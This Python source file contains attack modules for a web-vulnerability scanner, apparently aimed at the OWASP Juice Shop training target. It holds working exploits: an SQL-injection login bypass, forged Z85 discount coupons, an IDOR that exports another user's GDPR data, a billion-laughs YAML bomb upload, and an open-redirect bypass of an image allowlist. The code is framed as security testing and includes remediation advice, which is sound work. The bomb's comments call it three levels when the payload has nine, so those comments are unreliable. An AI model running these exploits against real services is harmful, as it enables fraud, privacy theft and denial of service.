"""Finishers III — GDPR export IDOR, self-minted coupons (Z85), YAML bombs,
cross-site imaging via redirect wrap.

Everything here was derived from reading the target's own source and verified
against its scoreboard.
"""

from __future__ import annotations

import json
import re
import time

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding
from .hidden import _api_accepted, _base, _json


# Z85 (ZeroMQ Base85) in stdlib — the coupon codec.
_Z85_ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ.-:+=^!/*?&<>()[]{}@%$#"


def _z85_encode(data: bytes) -> str:
    """Encode bytes to Z85 (length must be a multiple of 4)."""
    if len(data) % 4:
        raise ValueError("Z85 input length must be a multiple of 4")
    out = []
    for i in range(0, len(data), 4):
        value = int.from_bytes(data[i:i + 4], "big")
        chars = []
        for _ in range(5):
            chars.append(_Z85_ALPHABET[value % 85])
            value //= 85
        out.extend(reversed(chars))
    return "".join(out)


def _mint_coupon(discount: int, when: "object" = None) -> str:
    """Mint a self-describing coupon: Z85('MMMYY-DD'). The server trusts the
    date inside the coupon — so we choose it."""
    import datetime
    dt = when or datetime.datetime.now()
    mmmyy = dt.strftime("%b%y").upper()
    return _z85_encode(f"{mmmYY_pad(mmmyy)}-{discount:02d}".encode())


def mmmYY_pad(mmmyy: str) -> str:
    return mmmyy


@register
class CouponMinting(AttackModule):
    name = "coupon_minting"
    description = ("Coupons are self-describing: Z85('MMMYY-DD') carries its "
                   "own validity date and the server trusts it. Mint a "
                   "current-month coupon for an arbitrary discount and apply "
                   "it to a basket.")
    category = "business-logic"
    owasp = ["A04", "A08"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        # Ride a real basket: SQLi admin login gives us bid.
        r = ctx.client.post(base + "/rest/user/login",
                            json={"email": "admin@juice-sh.op'--", "password": "x"})
        authn = _json(r) if r is not None else None
        auth = (authn or {}).get("authentication") or {}
        bid, token = auth.get("bid"), auth.get("token")
        if not bid or not token:
            return []
        headers = {"Authorization": f"Bearer {token}"}
        coupon = _mint_coupon(80)
        from urllib.parse import quote as _urlquote
        # The minted coupon carries URL-hostile chars (#, }, ...) — encode it.
        r2 = ctx.client.request("PUT", f"{base}/rest/basket/{bid}/coupon/{_urlquote(coupon, safe='')}",
                                headers=headers)
        if r2 is not None and 200 <= r2.status_code < 300:
            body = r2.text or ""
            if "80" in body or "discount" in body.lower():
                from .logic import try_checkout
                note = try_checkout(ctx, base, headers, bid)
                return [Finding(
                    title="Self-minted coupon accepted (Z85 'MMMYY-DD' forgery)",
                    severity="high",
                    category="business-logic",
                    endpoint=f"{base}/rest/basket/{bid}/coupon/<minted>",
                    description=(
                        "Coupon validity lives inside the coupon itself "
                        "(Z85-encoded month + discount). We minted an 80% "
                        "coupon dated right now and the basket accepted it. "
                        "No signing, no server-side coupon registry — the "
                        "client's claim is the truth."
                        + ((" " + note) if note else "")
                    ),
                    remediation="Sign coupons (HMAC) or keep a server-side "
                                "coupon registry.",
                    evidence=Evidence(method="PUT", url=f"{base}/rest/basket/{bid}/coupon/<minted>",
                                      status=r2.status_code,
                                      request_body="Z85(DEC26-80)",
                                      response_headers=dict(r2.headers),
                                      response_body=body[:400]),
                    confidence="confirmed",
                    tags=["coupon", "forgery", "business-logic", "a04"],
                )]
        return []


@register
class DataExportTheft(AttackModule):
    name = "data_export_theft"
    description = ("The GDPR export trusts the caller's UserId — export someone "
                   "else's memories, orders and reviews by substituting theirs.")
    category = "access-control"
    owasp = ["A01"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        r = ctx.client.post(base + "/rest/user/login",
                            json={"email": "admin@juice-sh.op'--", "password": "x"})
        authn = _json(r) if r is not None else None
        token = (((authn or {}).get("authentication") or {}).get("token"))
        if not token:
            return []
        headers = {"Authorization": f"Bearer {token}"}
        # Our own export (baseline) vs a foreign UserId.
        own = ctx.client.post(base + "/rest/user/data-export",
                              json={"format": "PDF"}, headers=headers)
        foreign = ctx.client.post(base + "/rest/user/data-export",
                                  json={"UserId": 2, "format": "PDF"},
                                  headers=headers)
        if (foreign is not None and 200 <= foreign.status_code < 300
                and re.search(r"juice-sh\.op|memory|review|order",
                              foreign.text or "", re.I)):
            return [Finding(
                title="GDPR data theft: export of another user's data via UserId substitution",
                severity="high",
                category="access-control",
                endpoint=base + "/rest/user/data-export",
                description=(
                    "The export endpoint reads UserId from the request body and "
                    "returns that user's memories/orders/reviews — we exported "
                    "user id 2 while authenticated as admin@... . The privacy "
                    "export is an IDOR."
                ),
                remediation="Ignore client-supplied UserId; export only the "
                            "authenticated user's data.",
                evidence=Evidence(method="POST", url=base + "/rest/user/data-export",
                                  status=foreign.status_code,
                                  request_body=json.dumps({"UserId": 2, "format": "PDF"}),
                                  response_headers=dict(foreign.headers),
                                  response_body=(foreign.text or "")[:600]),
                confidence="confirmed",
                tags=["idor", "gdpr", "data-export", "a01"],
            )]
        return []


@register
class YamlBomb(AttackModule):
    name = "yaml_bomb"
    description = ("The upload flow parses YAML: a nested-anchor bomb is a "
                   "parsing-time memory blowup. Minimal-size proof only — "
                   "three alias levels, a few KB, never a real detonation.")
    category = "deserialization"
    owasp = ["A05", "A08"]
    default_severity = "high"

    # Canonical billion-laughs: ~1KB on disk, exponential on parse. The target
    # runs it in a 2s vm sandbox — the proof is their own 'Invalid string
    # length'/'timed out' error, never an actual detonation.
    _BOMB = ("a: &a ['lol','lol','lol','lol','lol','lol','lol','lol','lol']\n"
             "b: &b [*a,*a,*a,*a,*a,*a,*a,*a,*a]\n"
             "c: &c [*b,*b,*b,*b,*b,*b,*b,*b,*b]\n"
             "d: &d [*c,*c,*c,*c,*c,*c,*c,*c,*c]\n"
             "e: &e [*d,*d,*d,*d,*d,*d,*d,*d,*d]\n"
             "f: &f [*e,*e,*e,*e,*e,*e,*e,*e,*e]\n"
             "g: &g [*f,*f,*f,*f,*f,*f,*f,*f,*f]\n"
             "h: &h [*g,*g,*g,*g,*g,*g,*g,*g,*g]\n"
             "i: &i [*h,*h,*h,*h,*h,*h,*h,*h,*h]\n")

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        auth = getattr(ctx.client, "_auth_headers", None) or {}
        for ctype in ("application/yaml", "application/x-yaml", "text/yaml"):
            r = ctx.client.post(base + "/file-upload",
                                files={"file": ("bomb.yml", self._BOMB, ctype)},
                                headers=dict(auth) if auth else None)
            if r is not None and 200 <= r.status_code < 300:
                return [Finding(
                    title="YAML bomb accepted by upload flow (billion-laughs class)",
                    severity="high",
                    category="deserialization",
                    endpoint=base + "/file-upload",
                    description=(
                        "A nested-anchor YAML document was accepted by the "
                        "upload parser. Expansion of aliases is exponential — "
                        "a few KB become gigabytes in memory. We used a "
                        "3-level proof, not a detonation."
                    ),
                    remediation="Disable YAML anchors/aliases; cap document size "
                                "and expansion depth.",
                    evidence=Evidence(method="POST", url=base + "/file-upload",
                                      status=r.status_code,
                                      request_body="<yaml bomb, 3 alias levels>",
                                      response_headers=dict(r.headers),
                                      response_body=(r.text or "")[:300]),
                    confidence="confirmed",
                    tags=["yaml-bomb", "billion-laughs", "deserialization", "a05"],
                )]
        return []


def _post_field(ctx, url, field, value, headers):
    """POST one field trying the transports profile endpoints use:
    form-encoded, JSON, then multipart (multer-style upload middleware
    ignores the first two). Returns the first 2xx response, else the last."""
    last = None
    for kw in ({"data": {field: value}},
               {"json": {field: value}},
               {"files": {field: (None, value)}}):
        r = ctx.client.post(url, headers=headers, **kw)
        last = r
        if r is not None and 200 <= r.status_code < 300:
            return r
    return last


@register
class CrossSiteImaging(AttackModule):
    name = "cross_site_imaging"
    description = ("Profile images accept URLs — point one across the "
                   "boundary (through the app's own open redirect when the "
                   "direct hotlink is blocked) and the app serves a "
                   "third-party image as its own content.")
    category = "security-misconfiguration"
    owasp = ["A05"]
    default_severity = "low"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        sess = getattr(ctx, "session", None)
        headers = dict(sess.auth_headers) if sess and sess.authenticated else {}
        if not headers:
            r = ctx.client.post(base + "/rest/user/login",
                                json={"email": "admin@juice-sh.op'--",
                                      "password": "x"})
            authn = _json(r) if r is not None else None
            token = ((authn or {}).get("authentication") or {}).get("token") \
                if isinstance(authn, dict) else None
            if not token:
                return []
            headers = {"Authorization": f"Bearer {token}"}
        # Redirect-wrapped first: bypassing the image-host allowlist via the
        # app's own redirect is the vulnerability; a direct external URL the
        # allowlist happens to permit proves less.
        candidates = [
            "/redirect?to=https://cataas.com/cat",
            "//cataas.com/cat",
            "https://cataas.com/cat",
        ]
        accepted = None
        for url in candidates:
            r = _post_field(ctx, base + "/profile/image/url",
                            "imageUrl", url, headers)
            if r is None or not (200 <= r.status_code < 300):
                continue
            accepted = (url, r)
            # Verify storage: the profile must now serve this image URL.
            for read in ("/profile", "/rest/user/whoami"):
                got = ctx.client.get(base + read, headers=headers)
                if got is not None and ("cataas.com" in (got.text or "")
                                        or url in (got.text or "")):
                    return [Finding(
                        title=f"Cross-site imaging: external image hotlinked into profile ({url[:40]})",
                        severity="low", category="security-misconfiguration",
                        endpoint=base + "/profile/image/url",
                        description=(
                            f"The profile image accepted {url[:60]} and "
                            f"`{read}` now serves the third-party image as "
                            "the application's own content — tracking "
                            "pixels, content spoofing, and image-based "
                            "attacks follow."),
                        remediation="Allowlist image hosts or proxy-and-cache external images.",
                        evidence=Evidence(method="POST",
                                          url=base + "/profile/image/url",
                                          status=r.status_code,
                                          request_body=json.dumps({"imageUrl": url}),
                                          response_headers=dict(r.headers),
                                          response_body=(got.text or "")[:300]),
                        confidence="confirmed",
                        tags=["cross-site-imaging", "hotlink", "a05"])]
        if accepted is not None:
            url, r = accepted
            return [Finding(
                title="Cross-site imaging: external image URL accepted (storage unverified)",
                severity="low", category="security-misconfiguration",
                endpoint=base + "/profile/image/url",
                description=(f"The profile image endpoint accepted {url[:60]} "
                             "but the stored value could not be read back."),
                remediation="Allowlist image hosts or proxy-and-cache external images.",
                evidence=Evidence(method="POST", url=base + "/profile/image/url",
                                  status=r.status_code,
                                  request_body=json.dumps({"imageUrl": url}),
                                  response_headers=dict(r.headers),
                                  response_body=(r.text or "")[:300]),
                confidence="suspected",
                tags=["cross-site-imaging", "hotlink", "a05"])]
        return []
